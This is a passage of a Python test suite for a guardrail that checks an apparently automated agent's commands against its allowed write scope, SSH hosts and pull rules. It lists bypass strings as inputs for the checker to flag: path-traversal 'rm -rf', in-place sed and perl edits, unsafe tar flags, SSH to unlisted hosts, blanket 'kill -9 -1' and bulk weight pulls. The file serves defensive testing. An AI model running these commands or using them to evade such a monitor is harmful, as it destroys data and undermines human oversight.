        "rm -rf D:/ws/exp/*/../../outside",
        # Finding 3: combined short flags on sed / perl
        "ssh gpu-box \"sed -Ei 's/a/b/' /srv/outside.txt\"",
        "ssh gpu-box \"sed -ri 's/a/b/' /srv/outside.txt\"",
        "ssh gpu-box \"perl -pi -e 's/a/b/' /srv/outside.txt\"",
        "ssh gpu-box \"perl -0pi -e 's/a/b/' /srv/outside.txt\"",
        # Finding 4: git apply --stat --apply actually writes!
        "git -C D:/ws apply --stat --apply D:/ws/exp/fix.diff",
        # Finding 9: ? lease vs * target, and brace expansion with ..
        "ssh gpu-box 'rm -rf /srv/run*'",
        "ssh gpu-box 'rm -rf /srv/exp/{,../data}'",
        # Finding 11: truncated /t… or /tmp… must NOT pass as /tmp/wf_ scratch
        "echo " + ("a" * 440) + "; ssh gpu-box 'echo x > /tmp\u2026'",
        # Finding 20: rm -rf in pwsh dialect is recursive (no .new exemption)
        "rm -rf D:/ws/code/exact_file.py.new",
    ])
    def test_hardened_write_scope_bypasses_all_flagged(self, bad_cmd: str) -> None:
        jid = "wf_20261215_010000_aa11bb"
        ev = _make_ev(commands=[bad_cmd])
        details = scope_flag_details(
            ev, read_only=False, job_id=jid,
            artifacts=f"D:/ws/.workfusion/jobs/{jid}/artifacts",
            ssh_hosts=["gpu-box"],
            write_scope=[
                "D:/ws/exp",
                "D:/ws/code/exact_file.py",
                "gpu-box:/srv/exp",
                "gpu-box:/srv/run?",
            ],
            workspace_dir="D:/ws",
        )
        assert "write_outside_scope" in _codes(details), f"Bypass missed: {bad_cmd}"

    @pytest.mark.parametrize("py_snippet", [
        "OUT = 'D:/ws/outside.csv'\nopen(OUT, 'w').write('x')\n",
        "from pathlib import Path\nPath('D:/ws/outside.txt').open('w')\n",
        "open(file='D:/ws/outside.txt', mode='a')\n",
        "import numpy as np\nnp.save('D:/ws/outside.npy', [1, 2])\n",
        "import torch\ntorch.save({'a': 1}, 'D:/ws/outside.pt')\n",
        "df.to_csv('D:/ws/outside.csv')\n",
        "import os\nos.symlink('D:/ws/outside.txt', 'D:/ws/exp/lnk')\n",
        "def write_later():\n    open(LATE_CONST, 'w')\nLATE_CONST = 'D:/ws/outside_late.txt'\n",
    ])
    def test_python_ast_writers_and_late_constants_flagged(self, py_snippet: str) -> None:
        jid = "wf_20261215_010000_aa11bb"
        art = f"D:/ws/.workfusion/jobs/{jid}/artifacts"
        ev = _make_ev(
            scripts={f"{art}/writer.py": py_snippet},
            local_scripts={f"{art}/writer.py"},
        )
        details = scope_flag_details(
            ev, read_only=False, job_id=jid, artifacts=art,
            ssh_hosts=[], write_scope=["D:/ws/exp"], workspace_dir="D:/ws",
        )
        assert "write_outside_scope" in _codes(details), f"Python write missed:\n{py_snippet}"

    def test_tar_unsafe_flags_flag_extract_dir_even_with_good_members(self, tmp_path: Path) -> None:
        ws = tmp_path / "ws"
        jid = "wf_20261215_010000_aa11bb"
        art = ws / ".workfusion" / "jobs" / jid / "artifacts"
        art.mkdir(parents=True)
        good_tar = art / "good.tar.gz"
        with tarfile.open(good_tar, "w:gz") as tf:
            info = tarfile.TarInfo("exp/ok.json")
            raw = b"{}"
            info.size = len(raw)
            tf.addfile(info, io.BytesIO(raw))

        for cmd in (
            f"tar -P -xzf {good_tar.as_posix()} -C {ws.as_posix()}",
            f"tar --transform='s|^|../|' -xzf {good_tar.as_posix()} -C {ws.as_posix()}",
            f"tar --strip-components=1 -xzf {good_tar.as_posix()} -C {ws.as_posix()}",
        ):
            ev = _make_ev(commands=[cmd])
            details = scope_flag_details(
                ev, read_only=False, job_id=jid, artifacts=str(art),
                ssh_hosts=[], write_scope=[f"{ws.as_posix()}/exp"], workspace_dir=str(ws),
            )
            assert "write_outside_scope" in _codes(details), f"Unsafe tar flag missed: {cmd}"

    @pytest.mark.parametrize("bad_ssh", [
        "ssh $h 'ls'",
        "scp D:/ws/exp/a.txt \"$H:/srv/x\"",
        "Invoke-Command -ComputerName $target -ScriptBlock { ls }",
        "ssh -F /tmp/custom_ssh_cfg gpu-box 'ls'",
    ])
    def test_unresolved_ssh_host_var_and_custom_config_flagged(self, bad_ssh: str) -> None:
        ev = _make_ev(commands=[bad_ssh])
        details = scope_flag_details(
            ev, read_only=False, job_id="wf_20261215_010000_aa11bb",
            artifacts="D:/ws/.workfusion/jobs/wf_20261215_010000_aa11bb/artifacts",
            ssh_hosts=["gpu-box"], write_scope=["D:/ws/exp"], workspace_dir="D:/ws",
        )
        assert "ssh_host_disallowed" in _codes(details), f"Missed SSH bypass: {bad_ssh}"

    def test_remote_shell_script_nested_ssh_to_other_host_flagged(self) -> None:
        jid = "wf_20261215_010000_aa11bb"
        art = f"D:/ws/.workfusion/jobs/{jid}/artifacts"
        ev = _make_ev(
            scripts={f"{art}/hop.sh": "#!/usr/bin/env bash\nssh evil-box 'ls'\n"},
            remote_scripts={f"{art}/hop.sh"},
            remote_script_cmds={f"{art}/hop.sh": [f"ssh gpu-box 'bash /tmp/wf_{jid}_hop.sh'"]},
        )
        details = scope_flag_details(
            ev, read_only=False, job_id=jid, artifacts=art,
            ssh_hosts=["gpu-box"], write_scope=["gpu-box:/srv/exp"], workspace_dir="D:/ws",
        )
        assert "ssh_host_disallowed" in _codes(details)

    @pytest.mark.parametrize("kill_cmd", [
        "ssh gpu-box 'kill -9 -1'",
        "ssh gpu-box 'kill 0'",
        "ssh gpu-box 'kill -- -12345'",
    ])
    def test_blanket_kill_variants_flagged(self, kill_cmd: str) -> None:
        ev = _make_ev(commands=[kill_cmd])
        details = scope_flag_details(
            ev, read_only=False, job_id="wf_20261215_010000_aa11bb",
            artifacts="D:/ws/.workfusion/jobs/wf_20261215_010000_aa11bb/artifacts",
            ssh_hosts=["gpu-box"], write_scope=["gpu-box:/srv/exp"], workspace_dir="D:/ws",
        )
        assert "blanket_kill" in _codes(details), f"Missed blanket kill: {kill_cmd}"

    @pytest.mark.parametrize("pull_cmd", [
        "scp gpu-box:/srv/data/store.mdb D:/ws/exp/",
        "scp gpu-box:/srv/data/sensor.bag D:/ws/exp/",
        "scp gpu-box:/srv/data/grid.nc D:/ws/exp/",
        "scp gpu-box:/srv/data/model.keras D:/ws/exp/",
        "scp gpu-box:/srv/data/custom.unknownbin D:/ws/exp/",
        "rclone copy remote:/srv/weights/best.pt D:/ws/exp/",
        "Copy-Item \\\\filesrv\\share\\weights.pt D:/ws/exp/",
    ])
    def test_allowlist_unknown_ext_rclone_and_unc_pulls_flagged(self, tmp_path: Path, pull_cmd: str) -> None:
        rules_p = tmp_path / "rules.json"
        rules_p.write_text(json.dumps({
            "no_bulk_pull": {"allowed_ext": [".log", ".json", ".txt", ".md"]},
        }), encoding="utf-8")
        flags, _ = evaluate_guardrails(
            configured_rules_file=rules_p,
            workspace_dir=str(tmp_path),
            commands=[pull_cmd],
            tool_paths=[], writes=[], scripts={},
            local_script_lines=[], remote_scripts={}, remote_script_cmds={}, brief_text="",
        )
        assert any("bulk pull" in f.lower() for f in flags), f"Missed pull: {pull_cmd}"

    def test_512_byte_magic_bytes_tar_and_gguf_caught(self, tmp_path: Path) -> None:
        rules_p = tmp_path / "rules.json"
        rules_p.write_text(json.dumps({"no_bulk_pull": {"max_bytes": 50_000_000}}), encoding="utf-8")
        landed = tmp_path / "pulled"
        landed.mkdir()
        # Tar magic `ustar` at offset 257 inside an unlisted file
        tar_blob = bytearray(512)
        tar_blob[257:262] = b"ustar"
        (landed / "payload.opaque").write_bytes(bytes(tar_blob))
        flags, _ = evaluate_guardrails(
            configured_rules_file=rules_p,
            workspace_dir=str(tmp_path),
            commands=[f"scp -r gpu-box:/srv/out/ {landed.as_posix()}"],
            tool_paths=[], writes=[], scripts={},
            local_script_lines=[], remote_scripts={}, remote_script_cmds={}, brief_text="",
        )
        assert any("disallowed extension" in f for f in flags), flags

    def test_static_reverify_codes_subset_of_known_and_fail_closed_reverify(self, tmp_path: Path) -> None:
        from ztc_workfusion.verify import KNOWN_FLAG_CODES, _STATIC_REVERIFY_CODES

        assert _STATIC_REVERIFY_CODES <= KNOWN_FLAG_CODES

        ws = tmp_path / "ws"
        ws.mkdir()
        (ws / ".workfusion").mkdir()
        # Scenario A: executed script deleted after job ended + pulled file deleted + rules file removed
        jid = "wf_20261210_140000_abcdef"
        jdir = ws / ".workfusion" / "jobs" / jid
        (jdir / "artifacts").mkdir(parents=True)
        deleted_script = (jdir / "artifacts" / "gone_writer.py").as_posix()
        prev_ver = {
            "ok": False,
            "flags": [
                "write in a script it ran outside write_scope (1x), e.g.: gone_writer.py: D:/ws/outside.txt",
                "bulk pull exceeds max_bytes (1x), e.g.: huge.json=60000000B > 50000000B (scp ...)",
                "test-set path touched (1x), e.g.: cat /srv/test/split.json",
            ],
            "flag_details": [
                {"code": "write_outside_scope", "severity": "blocking",
                 "text": "write in a script it ran outside write_scope (1x), e.g.: gone_writer.py: D:/ws/outside.txt"},
                {"code": "bulk_pull_size", "severity": "blocking",
                 "text": "bulk pull exceeds max_bytes (1x), e.g.: huge.json=60000000B > 50000000B (scp ...)"},
                {"code": "test_set_touched", "severity": "blocking",
                 "text": "test-set path touched (1x), e.g.: cat /srv/test/split.json"},
            ],
            "flags_blocking": 3,
            "flags_info": 0,
            "checked": {"rules": {"file": "rules.json", "checks_run": 2, "hits": 2}},
        }
        _seed_job(ws, jid, prev_ver=prev_ver)
        # Write stream with write_file + python execution of the now-deleted script
        stream_evs = [
            {"event": "step_update", "step_update": {
                "step_index": 1, "state": "DONE", "step_type": "tool",
                "tool_name": "write_file", "tool_info": {"name": "write_file", "parameters": {"Path": deleted_script}},
            }},
            {"event": "step_update", "step_update": {
                "step_index": 2, "state": "DONE", "step_type": "tool",
                "tool_name": "run_command", "tool_info": {"name": "run_command", "parameters": {"CommandLine": f"python {deleted_script}"}},
            }},
        ]
        (jdir / "stream.ndjson").write_text("\n".join(json.dumps(e) for e in stream_evs) + "\n", encoding="utf-8")

        mgr = JobManager(WorkfusionConfig(state_dir=tmp_path / "state"))
        # No rules.json in ws -> rules_missing_or_broken=True -> preserves test_set_touched AND bulk_pull_size AND gone_writer.py!
        dry = mgr.reverify_jobs(job_ids=[jid], workspace_dir=ws, dry_run=True)
        after_codes = dry["jobs"][0]["after_codes"]
        assert "write_outside_scope" in after_codes
        assert "bulk_pull_size" in after_codes
        assert "test_set_touched" in after_codes

        # Explicit job_id path traversal rejected
        with pytest.raises(ValueError, match="Invalid job_id"):
            mgr.reverify_jobs(job_ids=["../escape"], workspace_dir=ws, dry_run=True)
